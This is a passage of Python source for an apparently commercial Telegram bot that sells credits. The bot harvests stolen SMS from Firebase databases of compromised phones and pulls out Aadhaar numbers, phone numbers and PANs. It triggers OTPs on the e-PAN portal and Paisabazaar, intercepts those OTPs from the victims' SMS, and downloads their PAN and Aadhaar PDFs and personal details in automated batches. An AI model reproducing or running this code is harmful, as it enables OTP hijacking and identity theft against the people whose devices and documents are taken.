            "details": details,
            "ack_num": resolved_ack,
            "pan": pan_no,
            "name": holder_name,
            "dob": dob,
            "remarks": remarks,
        }

        if include_adhar_pdf:
            adhar_b64 = details.get("aadhaarPdf") or details.get("eAadhaarPdf") or details.get("pdfBase64")
            if isinstance(adhar_b64, str) and adhar_b64.strip():
                raw_b64 = re.sub(r"^data:application/pdf;base64,", "", adhar_b64.strip())
                adhar_bytes = base64.b64decode(raw_b64)
                if adhar_bytes.startswith(b"%PDF"):
                    result["adhar_pdf"] = (f"id_{digits[-4:]}.pdf", adhar_bytes)

        return True, result
    except Exception as e:
        return False, str(e)[:36]

def process_adhar_to_pan_pdf(input_value: str):
    raw = (input_value or "").strip()
    ack_match = re.search(r"\b(FOS[A-Z0-9]+)\b", raw, re.IGNORECASE)
    id_match = re.search(r"\b(\d{12})\b", re.sub(r"\s+", " ", raw))
    if not ack_match or not id_match:
        return False, "Both Acknowledgement Number (FOS...) and 12-digit number are required."

    ack_num = ack_match.group(1).upper()
    digits = id_match.group(1)
    sess = None
    try:
        sess = _new_epan_session()
        return download_epan_pdf_with_session(sess, ack_num, digits)
    except Exception as e:
        return False, f"PDF Download Failed — {e}"
    finally:
        _close_epan_session(sess)

class FirebaseBatchBoard:
    def __init__(self, chat_id: int, message_id: int):
        self.chat_id = chat_id
        self.message_id = message_id
        self.last_update = 0.0
        self.last_text = ""

    def _build_board(self, panel_name: str, batch_num: int, total_done: int, ok_total: int, fail_total: int, slots: list):
        col1_w = 24
        header = f"{'DEVICE / MOBILE':<{col1_w}} | {'STATUS'}"
        sep = "-" * (col1_w + 30)
        done_in_batch = sum(1 for s in slots if s["done"])
        ok_in_batch = sum(1 for s in slots if s["ok"])
        fail_in_batch = sum(1 for s in slots if s["done"] and not s["ok"])

        rows = []
        for s in slots:
            c1 = html.escape(s["col_left"][:col1_w]).ljust(col1_w)
            rows.append(f"{c1} | {html.escape(s['status'][:38])}")
        table_body = "\n".join(rows) if rows else "Scanning available devices... | ⏳ Running"

        return (
            f"⚡ <b>FIREBASE AUTO BATCH (BATCH #{batch_num})</b>\n\n"
            f"💎 <b>Panel:</b> <code>{html.escape(panel_name)}</code>\n"
            f"📊 <b>Batch:</b> {done_in_batch}/{len(slots)} (🟢 {ok_in_batch} | 🔴 {fail_in_batch}) • "
            f"<b>Total:</b> {total_done} (🟢 {ok_total} | 🔴 {fail_total})\n\n"
            f"<pre>{header}\n{sep}\n{table_body}</pre>"
        )

    async def render(
        self,
        panel_name: str,
        batch_num: int,
        total_done: int,
        ok_total: int,
        fail_total: int,
        slots: list,
        force: bool = False,
        reply_markup=None,
    ):
        now = time.monotonic()
        if not force and (now - self.last_update < 1.0):
            return
        board = self._build_board(panel_name, batch_num, total_done, ok_total, fail_total, slots)
        if len(board) > 3950:
            board = board[:3950] + "\n<i>...truncated</i>"
        if board == self.last_text and not force:
            return
        res = await asyncio.to_thread(
            safe_edit_message,
            self.chat_id,
            self.message_id,
            board,
            reply_markup if reply_markup is not None else get_cancel_keyboard(),
        )
        if res is not None:
            self.last_update = time.monotonic()
            self.last_text = board

def run_firebase_batch_workflow(chat_id: int, status_mid: int, mode: str, fb_urls: list):
    """
    Runs unlimited batches of up to MAX_BATCH_DEVICES (10) devices per batch.
    Never skips batches with fewer than 10 devices and switches Firebase DBs automatically.
    """
    def _is_stopped():
        return get_session(chat_id).get("step") != "running_firebase_batch"

    async def _runner():
        seen_device_keys = set()
        batch_num = 0
        total_devices_processed = 0
        total_pdfs_sent = 0
        ok_total = 0
        fail_total = 0
        last_panel = "firebase"
        completed_summaries = []
        agg_stats = {"online": 0, "with_msgs": 0, "with_phones": 0, "with_ids": 0}
        board = FirebaseBatchBoard(chat_id, status_mid)
        browser_sem = asyncio.Semaphore(2)
        fb_index = 0
        db_queue = []

        connector = aiohttp.TCPConnector(limit=50)
        async with aiohttp.ClientSession(connector=connector) as http_session:
            while not _is_stopped():
                batch_devices = []

                while len(batch_devices) < MAX_BATCH_DEVICES and not _is_stopped():
                    if not db_queue:
                        if fb_index >= len(fb_urls):
                            break
                        active_fb = fb_urls[fb_index]
                        cur_panel = active_fb.split('//')[1].split('.')[0] if '//' in active_fb else active_fb
                        await asyncio.to_thread(
                            safe_edit_message,
                            chat_id,
                            status_mid,
                            f"🔄 <b>Scanning Firebase DB ({fb_index + 1}/{len(fb_urls)}):</b> <code>{html.escape(cur_panel)}</code>...",
                            get_cancel_keyboard(),
                        )
                        fetched_devs, db_stats = await collect_firebase_db_devices(
                            http_session,
                            active_fb,
                            seen_device_keys=seen_device_keys,
                            limit=25,
                        )
                        for k in agg_stats:
                            agg_stats[k] += db_stats.get(k, 0)

                        # Filter devices suitable for the selected mode and avoid duplicates
                        for dev in fetched_devs:
                            if dev["device_key"] in seen_device_keys:
                                continue
                            if mode == "fb_to_adhar" and (dev["phones"] or dev["twelve_digit_ids"]):
                                db_queue.append(dev)
                            elif mode == "fb_to_pan_details" and (dev["twelve_digit_ids"] or dev["phones"] or dev["pans"]):
                                db_queue.append(dev)
                            elif mode in ("fb_to_pan_pdfs", "fb_to_adhar_pan_pdfs") and dev["twelve_digit_ids"]:
                                db_queue.append(dev)

                        fb_index += 1
                        if not db_queue:
                            continue

                    while db_queue and len(batch_devices) < MAX_BATCH_DEVICES:
                        cand = db_queue.pop(0)
                        if cand["device_key"] in seen_device_keys:
                            continue
                        seen_device_keys.add(cand["device_key"])
                        batch_devices.append(cand)

                    # Keep each batch scoped to one panel when possible before switching DBs
                    if batch_devices:
                        break

                if not batch_devices:
                    break

                batch_num += 1
                last_panel = batch_devices[0]["panel"]
                batch_start_idx = total_devices_processed + 1
                slots = []
                for pos, dev in enumerate(batch_devices, start=1):
                    global_idx = batch_start_idx + pos - 1
                    cid = dev["cid"]
                    phones = dev["phones"]
                    suffix_id = phones[0][-4:] if phones else cid[-4:]
                    tag = dev.get("tag") or f"@{cid[:8].upper()}"
                    slots.append({
                        "dev": dev,
                        "col_left": f"[{global_idx:02d}] …{suffix_id} ({tag})",
                        "status": "⏳ Queued...",
                        "done": False,
                        "ok": False,
                    })

                state_lock = asyncio.Lock()

                async def _render_cur(force: bool = False):
                    async with state_lock:
                        cur_done = total_devices_processed + sum(1 for s in slots if s["done"])
                    await board.render(last_panel, batch_num, cur_done, ok_total, fail_total, slots, force=force)

                await _render_cur(force=True)

                async def _handle_slot(slot: dict):
                    nonlocal total_pdfs_sent, ok_total, fail_total
                    dev = slot["dev"]
                    cid = dev["cid"]
                    fb_url = dev["firebase_url"]
                    phones = dev["phones"]
                    pans = dev["pans"]

                    if _is_stopped():
                        slot["status"] = "⏹️ Cancelled"
                        slot["done"] = True
                        return

                    if mode == "fb_to_adhar":
                        parts = []
                        if phones:
                            parts.append(", ".join(phones[:2]))
                        if dev["twelve_digit_ids"]:
                            parts.append(dev["twelve_digit_ids"][0])
                        async with state_lock:
                            if parts:
                                ok_total += 1
                                slot["ok"] = True
                                slot["status"] = f"🟢 {' | '.join(parts)}"
                                completed_summaries.append(f"{slot['col_left']} → {' | '.join(parts)}")
                            else:
                                fail_total += 1
                                slot["status"] = "❌ No phone/ID in SMS"
                            slot["done"] = True
                        await _render_cur()
                        return

                    if mode == "fb_to_pan_details":
                        # Priority 1: If PAN already present in SMS, report directly
                        if pans and not dev["twelve_digit_ids"]:
                            async with state_lock:
                                ok_total += 1
                                slot["ok"] = True
                                slot["status"] = f"🟢 PAN: {pans[0]}"
                                slot["done"] = True
                                completed_summaries.append(f"{slot['col_left']} → PAN: {pans[0]}")
                            await _render_cur()
                            return

                        # Priority 2: 12-digit Aadhaar present -> e-Portal OTP -> PAN details
                        if dev["twelve_digit_ids"]:
                            aadhaar_id = dev["twelve_digit_ids"][0]
                            slot["status"] = "📡 Sending e-Portal OTP..."
                            await _render_cur()
                            known_keys = await fetch_known_msg_keys(http_session, fb_url, cid, dev.get("known_keys"))
                            ok_init, init_res = await asyncio.to_thread(initiate_epan_otp_for_device, aadhaar_id)
                            if not ok_init:
                                async with state_lock:
                                    fail_total += 1
                                    slot["status"] = f"❌ {init_res}"
                                    slot["done"] = True
                                await _render_cur()
                                return

                            epan_sess = init_res["session"]
                            txn_no = init_res["txn_no"]
                            try:
                                slot["status"] = f"⏳ Waiting OTP ({OTP_TIMEOUT}s)..."
                                await _render_cur()
                                otp_val = await wait_for_device_otp_30s(
                                    http_session, fb_url, cid, known_keys, timeout_sec=OTP_TIMEOUT, stop_check=_is_stopped
                                )
                                if not otp_val:
                                    async with state_lock:
                                        fail_total += 1
                                        slot["status"] = "❌ OTP timeout (No SMS)"
                                        slot["done"] = True
                                    await _render_cur()
                                    return

                                slot["status"] = f"🔑 Verifying OTP {otp_val}..."
                                await _render_cur()
                                ok_ver, ver_res = await asyncio.to_thread(
                                    verify_epan_with_session, epan_sess, aadhaar_id, txn_no, otp_val, dev.get("ack_num", ""), False, False
                                )
                            finally:
                                _close_epan_session(epan_sess)

                            async with state_lock:
                                if ok_ver:
                                    ok_total += 1
                                    slot["ok"] = True
                                    pan_txt = ver_res.get("pan") or ver_res.get("ack_num") or "OK"
                                    nm_txt = ver_res.get("name") or ""
                                    slot["status"] = f"🟢 {pan_txt} ({nm_txt[:16]})" if nm_txt else f"🟢 {pan_txt}"
                                    completed_summaries.append(f"{slot['col_left']} → PAN: {pan_txt} | {nm_txt}")
                                else:
                                    fail_total += 1
                                    slot["status"] = f"❌ {ver_res}"
                                slot["done"] = True
                            await _render_cur()
                            return

                        # Priority 3: 10-digit phone -> Paisabazaar OTP -> PAN profile
                        if phones:
                            phone10 = phones[0]
                            async with browser_sem:
                                slot["status"] = "🌐 Sending PB OTP..."
                                await _render_cur()
                                known_keys = await fetch_known_msg_keys(http_session, fb_url, cid, dev.get("known_keys"))
                                driver = None
                                try:
                                    driver = await asyncio.to_thread(get_driver)
                                    ok_pb, pb_msg = await asyncio.to_thread(initiate_paisabazaar_login, driver, phone10)
                                    if not ok_pb:
                                        async with state_lock:
                                            fail_total += 1
                                            slot["status"] = f"❌ {str(pb_msg)[:30]}"
                                            slot["done"] = True
                                        await _render_cur()
                                        return

                                    slot["status"] = f"⏳ Waiting PB OTP ({OTP_TIMEOUT}s)..."
                                    await _render_cur()
                                    otp_val = await wait_for_device_otp_30s(
                                        http_session, fb_url, cid, known_keys, timeout_sec=OTP_TIMEOUT, stop_check=_is_stopped
                                    )
                                    if not otp_val:
                                        async with state_lock:
                                            fail_total += 1
                                            slot["status"] = "❌ PB OTP timeout"
                                            slot["done"] = True
                                        await _render_cur()
                                        return

                                    slot["status"] = f"🔑 Extracting ({otp_val})..."
                                    await _render_cur()
                                    ok_ext, ext_res = await asyncio.to_thread(submit_paisabazaar_otp_and_extract, driver, otp_val)
                                    async with state_lock:
                                        if ok_ext:
                                            ok_total += 1
                                            slot["ok"] = True
                                            pan_card = ext_res.get("panCard") or "N/A"
                                            full_nm = f"{ext_res.get('firstName', '')} {ext_res.get('lastName', '')}".strip()
                                            slot["status"] = f"🟢 {pan_card} ({full_nm[:14]})"
                                            completed_summaries.append(f"{slot['col_left']} → {pan_card} | {full_nm} | {phone10}")
                                        else:
                                            fail_total += 1
                                            slot["status"] = "❌ No PB profile data"
                                        slot["done"] = True
                                    await _render_cur()
                                except Exception as ex:
                                    async with state_lock:
                                        fail_total += 1
                                        slot["status"] = f"❌ {str(ex)[:30]}"
                                        slot["done"] = True
                                    await _render_cur()
                                finally:
                                    if driver:
                                        try:
                                            await asyncio.to_thread(driver.quit)
                                        except Exception:
                                            pass
                            return

                        async with state_lock:
                            fail_total += 1
                            slot["status"] = "❌ No phone/ID in SMS"
                            slot["done"] = True
                        await _render_cur()
                        return

                    # Modes: fb_to_pan_pdfs / fb_to_adhar_pan_pdfs
                    det_ok, det_res = obtain_device_details_and_id(dev)
                    if not det_ok:
                        async with state_lock:
                            fail_total += 1
                            slot["status"] = f"❌ {det_res}"
                            slot["done"] = True
                        await _render_cur()
                        return

                    aadhaar_id = det_res["id_number"]
                    ack_hint = det_res.get("ack_num", "")

                    # If both ACK (FOS...) and 12-digit ID are already in SMS, try direct PDF download first
                    if ack_hint:
                        slot["status"] = f"📄 Downloading ({ack_hint[:10]})..."
                        await _render_cur()
                        ok_dir, dir_res = await asyncio.to_thread(process_adhar_to_pan_pdf, f"{ack_hint} {aadhaar_id}")
                        if ok_dir:
                            pan_fname, pan_bytes = dir_res
                            await asyncio.to_thread(
                                send_document,
                                chat_id,
                                pan_bytes,
                                pan_fname,
                                f"📄 <b>PAN PDF</b> — <code>{html.escape(pan_fname)}</code> (Batch #{batch_num}, Device: <code>{html.escape(cid[:12])}</code>)",
                            )
                            async with state_lock:
                                total_pdfs_sent += 1
                                ok_total += 1
                                slot["ok"] = True
                                slot["status"] = f"🟢 Done ({det_res.get('name') or pan_fname})"
                                slot["done"] = True
                            await _render_cur()
                            return

                    # Snapshot known keys BEFORE triggering validateOTP
                    slot["status"] = "📡 Sending Aadhaar OTP..."
                    await _render_cur()
                    known_keys = await fetch_known_msg_keys(http_session, fb_url, cid, dev.get("known_keys"))
                    ok_init, init_res = await asyncio.to_thread(initiate_epan_otp_for_device, aadhaar_id)
                    if not ok_init:
                        async with state_lock:
                            fail_total += 1
                            slot["status"] = f"❌ {init_res}"
                            slot["done"] = True
                        await _render_cur()
                        return

                    epan_sess = init_res["session"]
                    txn_no = init_res["txn_no"]
                    try:
                        slot["status"] = f"⏳ Waiting OTP ({OTP_TIMEOUT}s)..."
                        await _render_cur()
                        otp_val = await wait_for_device_otp_30s(
                            http_session,
                            fb_url,
                            cid,
                            known_keys=known_keys,
                            timeout_sec=OTP_TIMEOUT,
                            stop_check=_is_stopped,
                        )
                        if not otp_val:
                            async with state_lock:
                                fail_total += 1
                                slot["status"] = "❌ OTP timeout (No SMS)"
                                slot["done"] = True
                            await _render_cur()
                            return

                        slot["status"] = f"🔑 Fetching PDF ({otp_val})..."
                        await _render_cur()
                        ok, res = await asyncio.to_thread(
                            verify_epan_with_session,
                            epan_sess,
                            aadhaar_id,
                            txn_no,
                            otp_val,
                            ack_hint,
                            True,
                            mode == "fb_to_adhar_pan_pdfs",
                        )
                    finally:
                        _close_epan_session(epan_sess)

                    if not ok:
                        async with state_lock:
                            fail_total += 1
                            slot["status"] = f"❌ {res}"
                            slot["done"] = True
                        await _render_cur()
                        return

                    pan_fname, pan_bytes = res["pan_pdf"]
                    holder = res.get("name") or det_res.get("name") or pan_fname
                    await asyncio.to_thread(
                        send_document,
                        chat_id,
                        pan_bytes,
                        pan_fname,
                        f"📄 <b>PAN PDF</b> — <code>{html.escape(pan_fname)}</code> (Batch #{batch_num}, Device: <code>{html.escape(cid[:12])}</code>)",
                    )

                    status_str = f"🟢 Done ({holder})"
                    if mode == "fb_to_adhar_pan_pdfs":
                        adhar_item = res.get("adhar_pdf")
                        if adhar_item:
                            adhar_fname, adhar_bytes = adhar_item
                            await asyncio.to_thread(
                                send_document,
                                chat_id,
                                adhar_bytes,
                                adhar_fname,
                                f"🪪 <b>Adhar PDF</b> — <code>{html.escape(adhar_fname)}</code> (Batch #{batch_num}, Device: <code>{html.escape(cid[:12])}</code>)",
                            )
                            status_str = f"🟢 Done ({holder} + PDF)"

                    async with state_lock:
                        total_pdfs_sent += 1
                        ok_total += 1
                        slot["ok"] = True
                        slot["status"] = status_str
                        slot["done"] = True
                    await _render_cur()

                await asyncio.gather(*(_handle_slot(s) for s in slots))
                total_devices_processed += len(slots)
                await _render_cur(force=True)

        if total_pdfs_sent > 0 or (mode in ("fb_to_adhar", "fb_to_pan_details") and ok_total > 0):
            deduct_credit(chat_id)

        if total_devices_processed == 0:
            await asyncio.to_thread(
                safe_edit_message,
                chat_id,
                status_mid,
                f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ <b>No matching online devices found in configured Firebase DBs.</b>\n"
                f"<i>(Online: {agg_stats['online']}, With SMS: {agg_stats['with_msgs']}, "
                f"With Phones: {agg_stats['with_phones']}, With 12-digit ID: {agg_stats['with_ids']})</i>",
                get_main_keyboard(chat_id),
            )
            return

        if completed_summaries:
            summary_text = "\n".join(f"• <code>{html.escape(x)}</code>" for x in completed_summaries[:30])
            if len(completed_summaries) > 30:
                summary_text += f"\n<i>...and {len(completed_summaries) - 30} more</i>"
            await asyncio.to_thread(
                send_message,
                chat_id,
                f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✅ <b>Batch Results ({ok_total}/{total_devices_processed} OK):</b>\n\n{summary_text}",
                get_main_keyboard(chat_id),
            )

        await board.render(
            last_panel,
            batch_num,
            total_devices_processed,
            ok_total,
            fail_total,
            slots,
            force=True,
            reply_markup=get_main_keyboard(chat_id),
        )

    try:
        if sys.platform.startswith("win"):
            asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
        asyncio.run(_runner())
    except Exception as e:
        safe_edit_message(
            chat_id,
            status_mid,
            f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ <b>Batch Error:</b> {html.escape(str(e))}",
            get_main_keyboard(chat_id),
        )
    finally:
        clear_session(chat_id)

# ============== MESSAGE HANDLER ENGINE ==============
def handle_message(chat_id, msg):
    message_text = msg.get('text', msg.get('caption', '')).strip()
    s = get_session(chat_id)
    current_step = s.get('step', 'main')
    d = s.get('data', {})

    _from = msg.get('from', {})
    referrer_id = d.get('referrer_id')
    ensure_user(
        chat_id,
        referrer_id=referrer_id,
        first_name=_from.get('first_name'),
        last_name=_from.get('last_name'),
        username=_from.get('username')
    )
    check_and_notify_expiry(chat_id)

    tag = get_user_log_tag(chat_id)
    logger.info(f"{tag} Msg: '{message_text[:60]}' | Step: {current_step}")

    if chat_id not in OWNER_IDS:
        u = get_user(chat_id)
        if u and u.get('banned'):
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ 🚫 access revoked ]</b>\n\nYour access has been revoked.")
            return

    if chat_id in OWNER_IDS and message_text.startswith('/'):
        if handle_owner_command(chat_id, message_text):
            return

    if chat_id in OWNER_IDS:
        if current_step == 'awaiting_key_credits':
            try:
                credits_val = int(message_text.strip())
                amount = d.get('key_amount', 1)
                keys_list = []
                for _ in range(amount):
                    key_code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=16))
                    keys_list.append(key_code)
                    keys_collection.insert_one({
                        "_id": key_code,
                        "credits": credits_val,
                        "used": False,
                        "created_by": chat_id,
                        "created_at": now_ist().isoformat()
                    })
                keys_str = "\n".join([f"<code>{k}</code>" for k in keys_list])
                clear_session(chat_id)
                send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ 🔢 limited keys generated ]</b>\n\n{keys_str}")
            except ValueError:
                send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✗  Enter a valid number of credits.")
            return

        if current_step == 'awaiting_key_days':
            try:
                days_val = int(message_text.strip())
                amount = d.get('key_amount', 1)
                keys_list = []
                for _ in range(amount):
                    key_code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=16))
                    keys_list.append(key_code)
                    keys_collection.insert_one({
                        "_id": key_code,
                        "credits": -1,
                        "days": days_val,
                        "used": False,
                        "created_by": chat_id,
                        "created_at": now_ist().isoformat()
                    })
                keys_str = "\n".join([f"<code>{k}</code>" for k in keys_list])
                clear_session(chat_id)
                send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ ♾️ unlimited keys generated ]</b>\n\n{keys_str}")
            except ValueError:
                send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✗  Enter a valid number of days.")
            return

        if current_step == 'awaiting_revoke_id':
            target_id_str = message_text.strip()
            if target_id_str.isdigit():
                u = users_col.find_one({"_id": target_id_str})
                if u:
                    users_col.update_one({"_id": target_id_str}, {"$set": {"credits": 0, "lifetime": False, "banned": True}})
                    clear_session(chat_id)
                    send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n<b>[ 🚫 access revoked ]</b>\n\n◆ ID — <code>{target_id_str}</code>")
                else:
                    send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n✗ User ID not found.")
            return

        if current_step == 'awaiting_search_user':
            query = message_text.strip()
            user_doc = get_user(query) if query.isdigit() else users_col.find_one({"username": {"$regex": f"^{query.lstrip('@')}$", "$options": "i"}})
            if user_doc:
                show_user_profile_admin(chat_id, user_doc.get('_id'))
                clear_session(chat_id)
            else:
                send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n❌ User not found.")
            return

        if current_step == 'awaiting_edit_user_credits':
            target_uid = d.get('target_uid')
            msg_id = d.get('msg_id')
            try:
                amount = int(message_text.strip())
                user_doc = users_col.find_one({"_id": target_uid})
                if user_doc:
                    new_credits = max(0, user_doc.get('credits', 0) + amount)
                    users_col.update_one({"_id": target_uid}, {"$set": {"credits": new_credits}})
                    invalidate_cached_user(target_uid)
                    show_user_profile_admin(chat_id, target_uid, msg_id)
                    clear_session(chat_id)
            except ValueError:
                send_message(chat_id, "❌ Invalid number.")
            return

        if current_step == 'awaiting_edit_user_unlimited':
            target_uid = d.get('target_uid')
            msg_id = d.get('msg_id')
            val_str = message_text.strip()
            if val_str == "-0":
                users_col.update_one({"_id": target_uid}, {"$set": {"lifetime": False}, "$unset": {"expiry": ""}})
                invalidate_cached_user(target_uid)
                show_user_profile_admin(chat_id, target_uid, msg_id)
                clear_session(chat_id)
                return
            try:
                val = int(val_str)
                if val == 0:
                    users_col.update_one({"_id": target_uid}, {"$set": {"lifetime": True}, "$unset": {"expiry": ""}})
                else:
                    expiry_dt = now_ist() + timedelta(days=val)
                    users_col.update_one({"_id": target_uid}, {"$set": {"lifetime": False, "expiry": expiry_dt.isoformat(), "is_premium": True}})
                invalidate_cached_user(target_uid)
                show_user_profile_admin(chat_id, target_uid, msg_id)
                clear_session(chat_id)
            except ValueError:
                send_message(chat_id, "❌ Invalid value.")
            return

        if current_step == 'awaiting_broadcast_user_id':
            query = message_text.strip()
            target_user_doc = users_col.find_one({"_id": query.lstrip('@')}) if query.lstrip('@').isdigit() else users_col.find_one({"username": {"$regex": f"^{query.lstrip('@')}$", "$options": "i"}})
            if not target_user_doc:
                send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n❌ User not found.")
                return
            set_session(chat_id, 'awaiting_broadcast_msg_single', {
                'target_uid': target_user_doc.get('_id'),
                'target_name': target_user_doc.get('first_name', 'Unknown'),
                'target_uname_str': f" (@{target_user_doc.get('username')})" if target_user_doc.get('username') else ""
            })
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\nSend text or photo for <b>{target_user_doc.get('first_name', 'Unknown')}</b>:")
            return

        if current_step == 'awaiting_broadcast_msg_all':
            photo = msg.get('photo')
            set_session(chat_id, 'awaiting_broadcast_confirm_all', {
                'broadcast_msg_id': msg.get('message_id'),
                'photo_file_id': photo[-1]['file_id'] if photo else None,
                'text_content': message_text
            })
            confirm_kb = {'inline_keyboard': [[{'text': '🚀 Send to All', 'callback_data': 'confirm_broadcast_all'}]]}
            send_message(chat_id, f"<b>📢 Confirm Broadcast to All?</b>", reply_markup=confirm_kb)
            return

        if current_step == 'awaiting_broadcast_msg_single':
            photo = msg.get('photo')
            set_session(chat_id, 'awaiting_broadcast_confirm_single', {
                **d,
                'broadcast_msg_id': msg.get('message_id'),
                'photo_file_id': photo[-1]['file_id'] if photo else None,
                'text_content': message_text
            })
            confirm_kb = {'inline_keyboard': [[{'text': f"🚀 Send to {d.get('target_name')}", 'callback_data': 'confirm_broadcast_single'}]]}
            send_message(chat_id, f"<b>📢 Confirm Send to {d.get('target_name')}?</b>", reply_markup=confirm_kb)
            return

    if message_text.lower() in ['/cancel', 'cancel', '/stop', 'stop']:
        driver = d.get('driver')
        if driver:
            try: driver.quit()
            except Exception: pass
        _close_epan_session(d.get('epan_sess'))
        clear_session(chat_id)
        send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<i>✗ Session cancelled.</i>", reply_markup=get_main_keyboard(chat_id))
        return

    if message_text.startswith('/start'):
        parts = message_text.split()
        if len(parts) == 2 and parts[1].startswith('ref_'):
            update_session_data(chat_id, 'referrer_id', parts[1].replace('ref_', ''))
        show_start_menu(chat_id, _from.get('first_name', 'User'))
        return

    if message_text.startswith('/redeem'):
        parts = message_text.split()
        if len(parts) == 2:
            key_code = parts[1].strip().upper()
            key_doc = keys_collection.find_one({"_id": key_code})
            if key_doc and not key_doc.get("used"):
                keys_collection.update_one({"_id": key_code}, {"$set": {"used": True, "used_by": chat_id, "used_at": now_ist().isoformat()}})
                cr_val = key_doc.get("credits", 0)
                if cr_val == -1:
                    days = key_doc.get("days", 0)
                    if days > 0:
                        new_expiry = (now_ist() + timedelta(days=days)).isoformat()
                        users_col.update_one({"_id": str(chat_id)}, {"$set": {"expiry": new_expiry, "is_premium": True}})
                        send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n◆ Unlimited access for {days} days activated!")
                    else:
                        add_credits(chat_id, 0, make_lifetime=True)
                        send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n◆ Lifetime access activated!")
                else:
                    add_credits(chat_id, cr_val)
                    send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n◆ +{cr_val} credits added!")
            else:
                send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✗ Invalid or already used key.")
        return

    if message_text.startswith('/buy'):
        show_buy_menu(chat_id)
        return

    if message_text.startswith('/referral'):
        show_referral_info(chat_id)
        return

    btn_clean = message_text.strip()
    if btn_clean in ('◆  Get Pan Card', '◆ Get Pan Card', 'Get Pan Card'):
        if MAINTENANCE_MODE and chat_id not in OWNER_IDS:
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n🔧 <b>Bot Under Maintenance</b>")
            return
        if not channel_gate(chat_id): return
        if not credit_gate(chat_id): return
        set_session(chat_id, 'awaiting_mobile', {})
        send_message(
            chat_id,
            f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ 📄 GET PAN CARD ]</b>\n\n▸ <b>Enter registered 10-digit mobile number:</b>",
            reply_markup=get_cancel_keyboard()
        )
        return

    if btn_clean in ('◇  Adhar to Pan', '◇ Adhar to Pan', 'Adhar to Pan'):
        if MAINTENANCE_MODE and chat_id not in OWNER_IDS:
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n🔧 <b>Bot Under Maintenance</b>")
            return
        if not channel_gate(chat_id): return
        if not credit_gate(chat_id): return
        send_message(
            chat_id,
            f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ 🪪 ADHAR TO PAN ]</b>\n\n"
            f"<i>Unlimited batches • max <code>{MAX_BATCH_DEVICES}</code>/batch • <code>{OTP_TIMEOUT}s</code> OTP timeout:</i>",
            reply_markup=get_adhar_to_pan_menu_keyboard()
        )
        return

    if btn_clean in ('◇  Credits', '◇ Credits'):
        show_credits_info(chat_id)
        return

    if btn_clean in ('◇  Buy Credits', '◇ Buy Credits'):
        show_buy_menu(chat_id)
        return

    if btn_clean in ('◇  Referral', '◇ Referral'):
        show_referral_info(chat_id)
        return

    if btn_clean in ('◇  About Bot', '◇ About Bot'):
        show_about_bot(chat_id)
        return

    if current_step == 'awaiting_firebase_batch_urls':
        mode = d.get('mode', 'fb_to_adhar')
        fb_urls = parse_firebase_links(message_text)
        if not fb_urls:
            send_message(
                chat_id,
                f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ Send valid Firebase database URL(s) (<code>*.firebaseio.com</code> or <code>*.firebasedatabase.app</code>):",
                reply_markup=get_cancel_keyboard(),
            )
            return

        status_msg = send_message(
            chat_id,
            f"⚡ <b>FIREBASE AUTO BATCH DOWNLOAD</b>\n\n<i>Scanning available online devices (max {MAX_BATCH_DEVICES}/batch, {OTP_TIMEOUT}s OTP timeout)...</i>",
        )
        status_mid = status_msg.get('result', {}).get('message_id') if status_msg else None
        set_session(chat_id, 'running_firebase_batch', {'mode': mode, 'fb_urls': fb_urls})
        threading.Thread(target=run_firebase_batch_workflow, args=(chat_id, status_mid, mode, fb_urls), daemon=True).start()
        return

    if current_step == 'awaiting_adhar_pdf_input':
        raw_val = message_text.strip()
        status_msg = send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n⏳ <b>Fetching PAN PDF...</b>")
        status_mid = status_msg.get('result', {}).get('message_id') if status_msg else None

        def _async_adhar_pdf():
            ok, res = process_adhar_to_pan_pdf(raw_val)
            clear_session(chat_id)
            if ok:
                filename, pdf_bytes = res
                deduct_credit(chat_id)
                edit_message(chat_id, status_mid, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✅ <b>PAN PDF Ready!</b>")
                send_document(chat_id, pdf_bytes, filename=filename, caption=f"📄 <b>{filename}</b>")
            else:
                edit_message(chat_id, status_mid, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ <b>{res}</b>", reply_markup=get_main_keyboard(chat_id))

        threading.Thread(target=_async_adhar_pdf, daemon=True).start()
        return

    if current_step == 'awaiting_mobile':
        num = message_text.strip()
        if not num.isdigit() or len(num) != 10:
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ Enter a valid 10-digit mobile number:", reply_markup=get_cancel_keyboard())
            return

        status_msg = send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n⏳ <b>Sending OTP...</b>")
        status_mid = status_msg.get('result', {}).get('message_id') if status_msg else None

        def _async_launch():
            try:
                driver = get_driver()
                ok, res_msg = initiate_paisabazaar_login(driver, num)
                if ok:
                    set_session(chat_id, 'awaiting_otp', {'mobile': num, 'driver': driver, 'start_time': time.time()})
